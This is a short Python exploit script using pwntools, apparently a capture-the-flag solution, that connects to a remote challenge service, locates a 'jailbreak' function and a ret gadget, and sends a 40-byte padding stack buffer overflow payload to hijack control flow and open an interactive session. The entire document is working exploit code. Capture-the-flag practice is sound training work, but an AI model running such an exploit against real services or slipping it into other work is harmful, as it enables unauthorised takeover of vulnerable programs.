from pwn import *

# context.log_level = 'debug'

exe = ELF('./challenge', checksec=False)

# p = process('./challenge')
p = remote('10.42.77.10', 1337)

jailbreak_addr = exe.symbols['jailbreak']

rop = ROP(exe)
ret_addr = rop.find_gadget(['ret'])[0]

log.success(f"Jailbreak Address: {hex(jailbreak_addr)}")
log.success(f"Ret Gadget Address: {hex(ret_addr)}")

offset = 40
padding = b'A' * offset

payload = padding
payload += p64(ret_addr)
payload += p64(jailbreak_addr)

p.recvuntil(b"How can I help you today?\n")

p.send(payload)

p.interactive()